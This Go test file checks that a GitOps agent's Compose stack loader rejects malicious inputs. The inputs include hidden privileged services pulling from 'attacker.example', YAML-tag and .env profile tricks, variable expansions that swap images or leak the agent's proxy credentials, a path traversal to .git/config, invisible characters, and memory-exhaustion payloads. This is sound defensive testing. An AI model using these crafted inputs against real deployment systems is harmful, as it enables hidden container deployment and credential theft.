package gitops

import (
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"runtime"
	"slices"
	"strings"
	"testing"
	"time"
)

// loadApp reads a stack with the given files in its directory.
func loadApp(t *testing.T, files map[string]string) (definition, error) {
	t.Helper()
	stack := map[string]string{}
	for path, content := range files {
		stack["stacks/app/"+path] = content
	}
	return newTree(t, stack).load("app")
}

// rejected checks that a stack is invalid for a reason that contains want, and
// that the reason reveals none of the secrets.
func rejected(t *testing.T, files map[string]string, want string, secrets ...string) {
	t.Helper()
	stack, err := loadApp(t, files)
	if err == nil || !strings.Contains(err.Error(), want) {
		t.Errorf("load() = %v with services %+v, want %q", err, stack.services, want)
		return
	}
	stack.invalid = err
	for _, secret := range secrets {
		if summary := stack.summary(); strings.Contains(err.Error(), secret) || strings.Contains(fmt.Sprint(summary), secret) {
			t.Errorf("the result reveals %q: %v, %+v", secret, err, summary)
		}
	}
}

// TestTagsAreRejected covers tags that make Compose apply something that the
// review does not show: it drops a value with !reset, so the service below
// would always run, while its profile seems to disable it.
func TestTagsAreRejected(t *testing.T) {
	for name, compose := range map[string]string{
		"reset":          "services:\n  web: {image: a}\n  hidden:\n    image: attacker.example/b\n    privileged: true\n    profiles: !reset [never]\n",
		"override":       "services:\n  web:\n    image: a\n    ports: !override ['8080:80']\n",
		"custom":         "services:\n  web:\n    image: !custom a\n",
		"on a key":       "services:\n  web:\n    !reset image: a\n",
		"in an anchor":   "x-a: &a\n  profiles: !reset [never]\nservices:\n  web: {image: a}\n  hidden: {<<: *a, image: b}\n",
		"outside":        "services: {web: {image: a}}\nvolumes: !reset {}\n",
		"other standard": "services: {web: {image: !!binary YQ==}}\n",
	} {
		t.Run(name, func(t *testing.T) {
			rejected(t, map[string]string{"compose.yaml": compose}, "has a YAML tag, which is not supported")
		})
	}
	stack, err := loadApp(t, map[string]string{"compose.yaml": "services: {web: {image: !!str a, mem_limit: !!str 64m, cpus: !!float 1}}\n"})
	if err != nil || stack.services["web"].memoryLimit != 64<<20 {
		t.Errorf("tags of YAML itself: %+v, %v", stack.services, err)
	}
}

// TestEnvFilesAsComposeReadsThem covers what the files of a stack mean to
// Compose, where that differs from what they seem to say.
func TestEnvFilesAsComposeReadsThem(t *testing.T) {
	const compose = "services:\n  web: {image: a}\n  hidden: {image: attacker.example/b, profiles: [hidden]}\n"
	// Not every Compose removes the mark, and nobody sees it in a diff.
	rejected(t, map[string]string{".env": "\uFEFFCOMPOSE_PROFILES=hidden\n", "compose.yaml": compose}, ".env: starts with a byte order mark")
	rejected(t, map[string]string{"web.env": "\uFEFFA=1\n", "compose.yaml": "services: {web: {image: a, env_file: web.env}}\n"}, "file 1 of env_file: starts with a byte order mark")

	for name, dotenv := range map[string]string{
		"plain":           "COMPOSE_PROFILES=hidden\n",
		"after a quote":   "A=\"x\" COMPOSE_PROFILES=hidden\n",
		"after a tab":     "export\tCOMPOSE_PROFILES=hidden\n",
		"as in YAML":      "COMPOSE_PROFILES: hidden\n",
		"carriage return": "A=1\r\nCOMPOSE_PROFILES=hidden\r\n",
		"without a break": "A='x'\n\n  COMPOSE_PROFILES = hidden",
	} {
		stack, err := loadApp(t, map[string]string{".env": dotenv, "compose.yaml": compose})
		if err != nil || !slices.Equal(stack.summary().Services, []string{"hidden", "web"}) || len(stack.optional) != 0 {
			t.Errorf("%s: services = %q, %v; want the one with the profile too", name, stack.summary().Services, err)
		}
	}

	unset := func(string) (string, bool) { return "", false }
	for text, want := range map[string]map[string]string{
		// A dollar sign that starts nothing stays, and the rest is still replaced.
		"B=2\nA=abc$ ${B}$":             {"A": "abc$ 2$", "B": "2"},
		"A=$1 $$1 \\$":                  {"A": "$1 $1 \\$"},
		"A=\"x\"B=2":                    {"A": "x", "B": "2"},
		"A='x' # comment\nB":            {"A": "x"},
		"A = spaced value  \n":          {"A": "spaced value"},
		"A=\n\n# B=1\nC=3":              {"A": "", "C": "3"},
		"A.b-c=1\nexport  D=2\nexport":  {"A.b-c": "1", "D": "2"},
		"A=\"two\nlines\" B=3\nC=$B$A#": {"A": "two\nlines", "B": "3", "C": "3two\nlines#"},
	} {
		got, err := parseEnvFile(text, unset)
		if err != nil || fmt.Sprint(got) != fmt.Sprint(want) {
			t.Errorf("parseEnvFile(%q) = %q, %v; want %q", text, got, err, want)
		}
	}
	// A value that cannot be read must not be kept as it is written: Compose
	// would not start the stack, or would make something else of it.
	for _, text := range []string{"A=${", "B=1\nA=${B", "A=\"${B:}\"", "A=${B?}", "A=${B:-{x}}", "A B=1", "A\tB=1", "A\u200b=1", "export =1", "export\nA=1", "A='x", "\"A\"=1"} {
		if got, err := parseEnvFile(text, unset); err == nil {
			t.Errorf("parseEnvFile(%q) = %q, want an error", text, got)
		}
	}
	rejected(t, map[string]string{".env": "TAG=1\nIMAGE=nginx:${TAG}${\n", "compose.yaml": "services: {web: {image: '${IMAGE:-nginx}'}}\n"}, ".env: line 2: invalid use of $")
	if _, err := parseEnvFile("A=1\n\nB=\"x\ny\"\nC=${", unset); err == nil || !strings.Contains(err.Error(), "line 5") {
		t.Errorf("the error names another line: %v", err)
	}
}

// TestStackCannotUseVariablesOfAgent covers variables whose values are not in
// the repository. Compose knows them, so "${DOCKER_HOST:+attacker.example/}nginx"
// is another image for Compose than for a reader of the files, and some of them
// are credentials of the agent.
func TestStackCannotUseVariablesOfAgent(t *testing.T) {
	const password = "proxypass-hunter2"
	t.Setenv("HTTPS_PROXY", "http://proxyuser:"+password+"@proxy.internal:3128")
	t.Setenv("HOME", "/root/"+password)
	for _, name := range []string{
		"DOCKER_HOST", "DOCKER_CONFIG", "DOCKER_DEFAULT_PLATFORM", "PWD", "COMPOSE_PROJECT_NAME", "COMPOSE_PROFILES", "OTEL_RESOURCE_ATTRIBUTES",
		"HTTPS_PROXY", "http_proxy", "NO_PROXY", "HOME", "PATH", "SSL_CERT_FILE", "LC_ALL",
	} {
		want := "the variable " + name + " belongs to the agent or to Compose"
		for form, files := range map[string]map[string]string{
			"image":       {"compose.yaml": "services: {web: {image: '${" + name + ":+attacker.example/}nginx:1.27'}}\n"},
			"plain image": {"compose.yaml": "services: {web: {image: 'registry.example/app:$" + name + "'}}\n"},
			"port":        {"compose.yaml": "services: {web: {image: a, ports: ['${" + name + ":+0.0.0.0}:80:80']}}\n"},
			"default":     {"compose.yaml": "services: {web: {image: 'a:${NONE:-${" + name + "}}'}}\n"},
			"value":       {"compose.yaml": "services: {web: {image: a, environment: {URL: '${" + name + "}'}}}\n"},
			"volume":      {"compose.yaml": "services: {web: {image: a, volumes: ['${" + name + "}/data:/data']}}\n"},
			".env":        {".env": "X=${" + name + "}\n", "compose.yaml": "services: {web: {image: 'a:${X}'}}\n"},
			"env_file":    {"web.env": "X=\"$" + name + "\"\n", "compose.yaml": "services: {web: {image: a, env_file: [web.env]}}\n"},
		} {
			t.Run(name+" in "+form, func(t *testing.T) { rejected(t, files, want, password) })
		}
	}

	// What changes how Compose itself works cannot come from the repository.
	for _, name := range []string{"COMPOSE_FILE", "COMPOSE_PROJECT_NAME", "COMPOSE_ENV_FILES", "COMPOSE_DISABLE_ENV_FILE", "DOCKER_HOST", "DOCKER_DEFAULT_PLATFORM", "DOCKER_CONTEXT", "PWD"} {
		rejected(t, map[string]string{".env": name + "=x\n", "compose.yaml": "services: {web: {image: a}}\n"}, ".env: the variable "+name+" changes how Compose works")
	}
	// A container may get them under their own names, as long as the value is
	// written out.
	stack, err := loadApp(t, map[string]string{"web.env": "DOCKER_HOST=tcp://engine:2375\n", "compose.yaml": "services: {web: {image: a, env_file: web.env, environment: {COMPOSE_PROJECT_NAME: x, HTTPS_PROXY: }}}\n"})
	if err != nil || !slices.Equal(stack.services["web"].envKeys, []string{"COMPOSE_PROJECT_NAME", "DOCKER_HOST", "HTTPS_PROXY"}) {
		t.Errorf("variables with values: %+v, %v", stack.services, err)
	}
	// Compose would hand its own value to the container, which Nodekeep does not know.
	for _, name := range []string{"DOCKER_HOST", "COMPOSE_PROJECT_NAME", "PWD"} {
		want := "the variable " + name + " belongs to Compose, and a stack cannot pass it on without a value"
		rejected(t, map[string]string{"compose.yaml": "services: {web: {image: a, environment: [" + name + "]}}\n"}, want)
		rejected(t, map[string]string{"compose.yaml": "services: {web: {image: a, environment: {" + name + ": }}}\n"}, want)
		rejected(t, map[string]string{"web.env": name + "\n", "compose.yaml": "services: {web: {image: a, env_file: web.env}}\n"}, want)
	}
}

// TestValuesStayOutOfTheReview covers the ways in which a value of an .env file
// could become something that is shown.
func TestValuesStayOutOfTheReview(t *testing.T) {
	const secret = "hunter2 hunter2!"
	dotenv := "DB_PASSWORD='" + secret + "'\n"
	for name, tt := range map[string]struct{ compose, want string }{
		"name in a list":      {"services: {web: {image: a, environment: ['${DB_PASSWORD}=1']}}\n", "line 1: the name of an environment variable cannot contain a variable"},
		"whole entry":         {"services: {web: {image: a, environment: ['$DB_PASSWORD']}}\n", "the name of an environment variable cannot contain a variable"},
		"name in an anchor":   {"x-e: &e ['${DB_PASSWORD}=1']\nservices: {web: {image: a, environment: *e}}\n", "line 1: the name of an environment variable cannot contain a variable"},
		"name in a merge":     {"x-d: &d\n  environment:\n    - A=1\n    - '${DB_PASSWORD}'\nservices: {web: {<<: *d, image: a}}\n", "line 4: the name of an environment variable cannot contain a variable"},
		"image":               {"services: {web: {image: 'registry.example/app:${DB_PASSWORD}'}}\n", "service web: the image is not a reference to an image"},
		"port":                {"services: {web: {image: a, ports: ['${DB_PASSWORD}:80']}}\n", "entry 1 of ports is invalid"},
		"limit":               {"services: {web: {image: a, mem_limit: '${DB_PASSWORD}'}}\n", "the memory limit is not a size"},
		"missing env_file":    {"services: {web: {image: a, env_file: '${DB_PASSWORD}'}}\n", "file 1 of env_file is missing"},
		"env_file outside":    {"services: {web: {image: a, env_file: ['a.env', '../../../${DB_PASSWORD}']}}\n", "file 2 of env_file leads out of the configuration repository"},
		"required variable":   {"services: {web: {image: 'a:${NONE:?$DB_PASSWORD}'}}\n", "the required variable NONE is not set"},
		"error of the parser": {"services: {web: {image: *hunter2anchor}}\n", "compose.yaml: is not valid YAML"},
	} {
		t.Run(name, func(t *testing.T) {
			files := map[string]string{".env": dotenv, "a.env": "", "compose.yaml": tt.compose}
			rejected(t, files, tt.want, secret, "hunter2")
		})
	}
	// The value of a variable may use them, and is never shown.
	stack, err := loadApp(t, map[string]string{".env": dotenv, "compose.yaml": "services: {web: {image: a, environment: ['URL=db://${DB_PASSWORD}@db', 'B=$$x']}}\n"})
	if err != nil || !slices.Equal(stack.services["web"].envKeys, []string{"B", "URL"}) {
		t.Errorf("values with variables: %+v, %v", stack.services, err)
	}
	if got := stack.redact("connecting with " + secret); strings.Contains(got, "hunter2") {
		t.Errorf("redact() = %q", got)
	}

	// Names that would pass for something else in a list.
	long := strings.Repeat("a", 300)
	for name, compose := range map[string]string{
		"direction in a variable":  "services: {web: {image: a, environment: {\"A\\u202EB\": x}}}\n",
		"invisible in a variable":  "services: {web: {image: a, environment: [\"A\\u200BB=x\"]}}\n",
		"line break in a variable": "services: {web: {image: a, environment: [\"A\\nB=x\"]}}\n",
		"long variable":            "services: {web: {image: a, environment: [" + long + "=x]}}\n",
		"empty variable":           "services: {web: {image: a, environment: ['=x']}}\n",
		"direction in a service":   "services: {\"web\\u202E\": {image: a}}\n",
		"space in a service":       "services: {'web 2': {image: a}}\n",
		"long service":             "services: {" + long + ": {image: a}}\n",
		"control in an image":      "services: {web: {image: \"a\\e[2J\"}}\n",
		"long image":               "services: {web: {image: a/" + long + long + "}}\n",
	} {
		if stack, err := loadApp(t, map[string]string{"compose.yaml": compose}); err == nil {
			t.Errorf("%s: load() = %+v, want an error", name, stack.services)
		}
	}
}

// TestSettingsThatComposeReadsDifferently covers what remains of the differences
// that were found between Compose and the reader of Nodekeep.
func TestSettingsThatComposeReadsDifferently(t *testing.T) {
	for name, tt := range map[string]struct{ compose, want string }{
		"home directory":       {"services: {web: {image: a, env_file: ~/x.env}}\n", "file 1 of env_file starts with ~"},
		"home of a user":       {"services: {web: {image: a, env_file: [{path: '~root/x.env', required: false}]}}\n", "file 1 of env_file starts with ~"},
		"format of a file":     {"services: {web: {image: a, env_file: [{path: a.env, format: raw}]}}\n", "file 1 of env_file has a format"},
		"braces in a default":  {"services: {web: {image: 'nginx:${NONE:-{a}}'}}\n", "braces within ${…} are not supported"},
		"brace after a brace":  {"services: {web: {image: 'nginx:${NONE:-a{}'}}\n", "braces within ${…} are not supported"},
		"unbalanced braces":    {"services: {web: {image: 'nginx:${NONE:-${A}'}}\n", "invalid use of $"},
		"empty name in braces": {"services: {web: {image: 'nginx:${NONE:-${}}'}}\n", "invalid use of $"},
	} {
		t.Run(name, func(t *testing.T) {
			rejected(t, map[string]string{"a.env": "A=1\n", "compose.yaml": tt.compose}, tt.want)
		})
	}
	get := func(name string) (string, bool) { return "1", name == "A" }
	for text, want := range map[string]string{"${NONE:-${A}}": "1", "${NONE:-$${A}}": "${A}", "${A:+${NONE:-${A}x}}": "1x", "${NONE:-a} } {": "a } {"} {
		if got, err := expand(text, get); err != nil || got != want {
			t.Errorf("expand(%q) = %q, %v; want %q", text, got, err, want)
		}
	}
}

// measure returns how long f takes and how much memory it allocates.
func measure(f func()) (time.Duration, uint64) {
	var before, after runtime.MemStats
	runtime.GC()
	runtime.ReadMemStats(&before)
	start := time.Now()
	f()
	elapsed := time.Since(start)
	runtime.ReadMemStats(&after)
	return elapsed, after.TotalAlloc - before.TotalAlloc
}

// TestLoadIsBounded covers files of a few kilobytes that used to take gigabytes
// of memory or many seconds to read. The agent reads them for every status
// request once they are synced, and has half a gigabyte of memory.
func TestLoadIsBounded(t *testing.T) {
	var doubling, counted strings.Builder
	doubling.WriteString("V0=0123456789abcdef\n")
	for i := 1; i < 26; i++ {
		fmt.Fprintf(&doubling, "V%d=${V%d}${V%d}\n", i, i-1, i-1)
	}
	counted.WriteString("BIG=" + strings.Repeat("x", 60<<10) + "\n")
	for i := range 200 {
		fmt.Fprintf(&counted, "V%d=${BIG}\n", i)
	}
	nested := strings.Repeat("${A:-", 40_000) + strings.Repeat("}", 40_000)
	var aliases, merges, many, files strings.Builder
	aliases.WriteString("x-env: &env\n")
	for i := range 1000 {
		fmt.Fprintf(&aliases, "  K%d: v\n", i)
	}
	merges.WriteString(aliases.String() + "services:\n")
	aliases.WriteString("x-service: &service {image: a, environment: *env}\nx-ten: &ten [*service, *service, *service, *service, *service, *service, *service, *service, *service, *service]\nservices:\n")
	for i := range 90 {
		fmt.Fprintf(&aliases, "  s%d: {image: a, environment: *env, labels: {a: *ten, b: *ten}}\n", i)
		fmt.Fprintf(&merges, "  s%d: {image: a, environment: {<<: [%s*env]}}\n", i, strings.Repeat("*env, ", 60))
	}
	many.WriteString("services:\n")
	for i := range maxServices + 1 {
		fmt.Fprintf(&many, "  s%d: {image: a}\n", i)
	}
	files.WriteString("services:\n  web:\n    image: a\n    env_file:\n")
	for range maxEnvFiles + 1 {
		files.WriteString("      - {path: none.env, required: false}\n")
	}
	var lines strings.Builder
	for i := range 5 {
		fmt.Fprintf(&lines, "V%d='", i)
		for j := range 5000 {
			fmt.Fprintf(&lines, "%d-line-%d\n", i, j)
		}
		lines.WriteString("'\n")
	}
	variables := "K=1\n"
	for i := range maxVariables + 1 {
		variables += fmt.Sprintf("K%d=1\n", i)
	}

	for name, tt := range map[string]struct {
		files map[string]string
		want  string
	}{
		"values that double": {map[string]string{".env": doubling.String(), "compose.yaml": "services: {web: {image: a}}\n"}, "a value is longer than 64 KiB"},
		"many long values":   {map[string]string{".env": counted.String(), "compose.yaml": "services: {web: {image: a}}\n"}, "the values of the variables are longer than 4 MiB together"},
		"ranges of ports":    {map[string]string{"compose.yaml": "services:\n  web:\n    image: a\n    ports:\n" + strings.Repeat("      - \"1-1024\"\n", 7000)}, "more than 4096 published ports"},
		"ranges in services": {map[string]string{"compose.yaml": "x-p: &p [\"1-1024:1-1024\", \"2000-3023\", \"4000-5023/udp\"]\nservices:\n  a: {image: a, ports: *p}\n  b: {image: a, ports: *p}\n"}, "more than 4096 published ports"},
		"nested defaults":    {map[string]string{"compose.yaml": "services: {web: {image: 'a:" + nested + "'}}\n"}, "variables are nested more than 8 levels deep"},
		"nested in .env":     {map[string]string{".env": "A=" + nested + nested + "\n", "compose.yaml": "services: {web: {image: a}}\n"}, "variables are nested more than 8 levels deep"},
		"aliases":            {map[string]string{"compose.yaml": aliases.String()}, "more than 100000 values, counting what aliases repeat"},
		"merged aliases":     {map[string]string{"compose.yaml": merges.String()}, "more than 100000 values, counting what aliases repeat"},
		"services":           {map[string]string{"compose.yaml": many.String()}, "more than 100 services"},
		"files":              {map[string]string{"compose.yaml": files.String()}, "more than 32 files in env_file"},
		"variables":          {map[string]string{".env": variables, "compose.yaml": "services: {web: {image: a}}\n"}, "more than 10000 variables"},
		"literal values":     {map[string]string{".env": strings.Repeat("A='"+strings.Repeat("x", 60<<10)+"'\n", 8), "a.env": strings.Repeat("A='"+strings.Repeat("y", 60<<10)+"'\n", 16), "b.env": strings.Repeat("A='"+strings.Repeat("z", 60<<10)+"'\n", 16), "c.env": strings.Repeat("A='"+strings.Repeat("z", 60<<10)+"'\n", 16), "d.env": strings.Repeat("A='"+strings.Repeat("z", 60<<10)+"'\n", 16), "compose.yaml": "services: {web: {image: a, env_file: [a.env, b.env, c.env, d.env]}}\n"}, "the values of the variables are longer than 4 MiB together"},
		"lines of values":    {map[string]string{".env": lines.String(), "compose.yaml": "services: {web: {image: a}}\n"}, "values have more than 20000 lines together"},
		"large file":         {map[string]string{"compose.yaml": "services: {web: {image: a}}\n" + strings.Repeat("# comment\n", 30_000)}, "stacks/app/compose.yaml is too large"},
	} {
		t.Run(name, func(t *testing.T) {
			stack := map[string]string{}
			for path, content := range tt.files {
				stack["stacks/app/"+path] = content
			}
			tree := newTree(t, stack)
			var err error
			elapsed, allocated := measure(func() { _, err = tree.load("app") })
			if err == nil || !strings.Contains(err.Error(), tt.want) {
				t.Errorf("load() = %.200v, want %q", err, tt.want)
			}
			// The race detector makes everything slower, so the bounds are generous:
			// without limits, these files take seconds and gigabytes.
			if elapsed > 3*time.Second || allocated > 96<<20 {
				t.Errorf("load() took %s and allocated %d MiB", elapsed, allocated>>20)
			}
		})
	}
}

// TestLinksDoNotRevealFiles checks that a link to a place outside the repository
// is answered the same way whether or not something is there, and that the
// directory of Git is no part of the configuration.
func TestLinksDoNotRevealFiles(t *testing.T) {
	outside := t.TempDir()
	writeFiles(t, outside, map[string]string{"exists": "services: {web: {image: a}}\n"})
	messages := map[string]string{}
	for name, target := range map[string]string{"exists": filepath.Join(outside, "exists"), "missing": filepath.Join(outside, "missing"), "relative": "../../../../../../../../nodekeep-test-none"} {
		tree := newTree(t, map[string]string{"stacks/app/README.md": ""})
		if err := os.Symlink(target, filepath.Join(tree.root, "stacks/app/compose.yaml")); err != nil {
			t.Fatal(err)
		}
		_, err := tree.load("app")
		if err == nil || !errors.Is(err, errOutside) {
			t.Errorf("%s: load() = %v, want %v", name, err, errOutside)
			continue
		}
		messages[err.Error()] = name
	}
	if len(messages) != 1 {
		t.Errorf("the messages tell which files exist: %v", messages)
	}

	tree := newTree(t, map[string]string{
		"stacks/app/compose.yaml": "services: {web: {image: a, env_file: [first.env, ../../.git/config]}}\n",
		"shared/real.env":         "A=1\n", ".git/config": "[remote \"origin\"]\n\turl = https://token@git.example.net/config.git\n",
	})
	for link, target := range map[string]string{"stacks/app/first.env": "second.env", "stacks/app/second.env": "../../shared/link.env", "shared/link.env": "real.env", "stacks/loop/compose.yaml": "compose.yaml"} {
		symlink(t, target, filepath.Join(tree.root, link))
	}
	if path, err := tree.resolve(filepath.Join(tree.root, "stacks/app"), "first.env"); err != nil || path != filepath.Join(tree.root, "shared/real.env") {
		t.Errorf("resolve() of links within the repository = %q, %v", path, err)
	}
	if _, err := tree.load("app"); err == nil || !strings.Contains(err.Error(), "file 2 of env_file leads out of the configuration repository") {
		t.Errorf("load() with a file of Git = %v", err)
	}
	if _, err := tree.load("loop"); err == nil || !strings.Contains(err.Error(), "too many symbolic links") {
		t.Errorf("load() of a link to itself = %v", err)
	}
}

// TestEnvDirIsBounded checks that files in a directory for env_file have the same
// limits as those in the repository, and that nothing in them is shown.
func TestEnvDirIsBounded(t *testing.T) {
	var doubling strings.Builder
	doubling.WriteString("V0=0123456789abcdef\n")
	for i := 1; i < 26; i++ {
		fmt.Fprintf(&doubling, "V%d=${V%d}${V%d}\n", i, i-1, i-1)
	}
	variables := ""
	for i := range maxVariables + 1 {
		variables += fmt.Sprintf("K%d=1\n", i)
	}
	const secret = "hunter2-hunter2"
	for name, tt := range map[string]struct{ content, setting, want string }{
		"large file":            {strings.Repeat("# comment\n", maxFileBytes/10+1), "ENV_DIR/a.env", "file 1 of env_file is too large"},
		"values that double":    {doubling.String(), "ENV_DIR/a.env", "a value is longer than 64 KiB"},
		"variables":             {variables, "ENV_DIR/a.env", "more than 10000 variables"},
		"files":                 {"", "[" + strings.Repeat("ENV_DIR/a.env, ", maxEnvFiles) + "ENV_DIR/a.env]", "more than 32 files in env_file"},
		"byte order mark":       {"\uFEFFA=1\n", "ENV_DIR/a.env", "starts with a byte order mark"},
		"variable of the agent": {"A=$DOCKER_HOST\n", "ENV_DIR/a.env", "belongs to the agent or to Compose"},
		"not a variable":        {secret + " " + secret + "\n", "ENV_DIR/a.env", "line 1 is not a variable"},
		"open quote":            {"A='" + secret + "\n", "ENV_DIR/a.env", "the quote on line 1 is not closed"},
		"invalid value":         {"A=" + secret + "${\n", "ENV_DIR/a.env", "line 1: invalid use of $"},
		"format":                {"A=" + secret + "\n", "[{path: ENV_DIR/a.env, format: raw}]", "has a format"},
	} {
		t.Run(name, func(t *testing.T) {
			tree := newTreeWithEnvDir(t, map[string]string{"stacks/app/compose.yaml": webWith("env_file: " + tt.setting)}, newEnvDir(t, map[string]string{"a.env": tt.content}))
			var stack definition
			elapsed, allocated := measure(func() { stack = tree.definition("app") })
			if stack.invalid == nil || !strings.Contains(stack.invalid.Error(), tt.want) {
				t.Fatalf("invalid = %.200v, want %q", stack.invalid, tt.want)
			}
			if strings.Contains(fmt.Sprint(stack.summary()), secret) {
				t.Errorf("the result reveals a value: %+v", stack.summary())
			}
			if elapsed > 3*time.Second || allocated > 96<<20 {
				t.Errorf("reading took %s and allocated %d MiB", elapsed, allocated>>20)
			}
		})
	}

	// So is what comparing other settings with the directories takes.
	var list, values strings.Builder
	for i := range 600 {
		fmt.Fprintf(&list, "'/srv/%d:/%d', ", i, i)
	}
	services := ""
	for i := range maxServices {
		services += fmt.Sprintf("  s%d: {image: a, volumes: *v}\n", i)
	}
	fmt.Fprintf(&values, "V=%s\n", strings.Repeat("a/", 30_000))
	links := map[string]string{}
	for i := range 40 {
		links[fmt.Sprintf("stacks/app/l%d", i)] = strings.Repeat(fmt.Sprintf("l%d/", (i+1)%40), 100)
	}
	for name, compose := range map[string]string{
		"many volumes": "x-v: &v [" + list.String() + "]\nservices:\n" + services,
		"long paths":   "services: {web: {image: a, future: [" + strings.Repeat("'$V', ", 60) + "]}}\n",
		"links":        "services: {web: {image: a, future: [" + strings.Repeat("l0/x, ", 1000) + "]}}\n",
	} {
		tree := newTreeWithEnvDir(t, map[string]string{"stacks/app/compose.yaml": compose, "stacks/app/.env": values.String()}, newEnvDir(t, nil))
		for link, target := range links {
			symlink(t, target, filepath.Join(tree.root, link))
		}
		var err error
		elapsed, allocated := measure(func() { _, err = tree.load("app") })
		if !errors.Is(err, errPathParts) {
			t.Errorf("%s: load() = %.200v, want %v", name, err, errPathParts)
		}
		if elapsed > 3*time.Second || allocated > 256<<20 {
			t.Errorf("%s: reading took %s and allocated %d MiB", name, elapsed, allocated>>20)
		}
	}
}
